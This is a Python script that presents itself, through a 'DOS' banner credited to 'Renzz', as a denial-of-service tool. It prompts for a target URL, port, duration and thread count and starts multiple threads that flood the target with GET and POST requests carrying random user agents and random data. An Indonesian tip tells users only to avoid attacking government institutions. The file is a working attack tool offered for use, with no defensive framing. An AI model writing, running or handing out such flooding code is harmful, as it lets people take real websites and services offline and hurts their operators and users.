import sys
import threading
import time
import requests
import os
import random

BANNER = """
▓█████▄  ▒█████    ██████ 
▒██▀ ██▌▒██▒  ██▒▒██    ▒ 
░██   █▌▒██░  ██▒░ ▓██▄   
░▓█▄   ▌▒██   ██░  ▒   ██▒
░▒████▓ ░ ████▓▒░▒██████▒▒
 ▒▒▓  ▒ ░ ▒░▒░▒░ ▒ ▒▓▒ ▒ ░
 ░ ▒  ▒   ░ ▒ ▒░ ░ ░▒  ░ ░
 ░ ░  ░ ░ ░ ░ ▒  ░  ░  ░  
   ░        ░ ░        ░  
 ░                        
_____________________________
Author: Renzz
Tips: jangan dibuat serang instansi jing
_____________________________
"""

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.114 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.212 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPad; CPU OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Mobile/15E148 Safari/604.1"
]

def random_headers():
    return {
        "User-Agent": random.choice(USER_AGENTS),
        "Accept": "*/*",
        "Accept-Language": "en-US,en;q=0.5",
        "Accept-Encoding": "gzip, deflate",
        "Connection": "keep-alive"
    }

def random_payload():
    return {"data": os.urandom(random.randint(64, 1024)).hex()}

def attack_loop(target_url, target_port, stop_event, thread_id):
    target = f"{target_url}:{target_port}" if target_port else target_url
    with requests.Session() as s:
        s.headers.update(random_headers())
        while not stop_event.is_set():
            try:
                s.get(target, timeout=5)
                s.post(target, data=random_payload(), timeout=5)
            except:
                pass

def main():
    print(BANNER)
    url = input("Masukkan url: ").strip()
    port = input("Port: ").strip()
    duration = int(input("Duration: "))
    thread_count = int(input("Threads: "))

    stop_flag = threading.Event()
    threads = []

    for i in range(thread_count):
        t = threading.Thread(target=attack_loop, args=(url, port, stop_flag, i+1))
        threads.append(t)
        print(f"ATTACK TO {url}:{port} STARTED")
        t.start()

    try:
        time.sleep(duration)
    except KeyboardInterrupt:
        who = os.getlogin()
        print(f"\nSERANGAN DIHENTIKAN CTRL-C OLEH {who},ENTER KE HALAMAN UTAMA....")
        stop_flag.set()
        for t in threads:
            t.join()
        sys.exit(0)

    stop_flag.set()
    for t in threads:
        t.join()
    print("ATTACK SELESAI")

if __name__ == "__main__":
    main()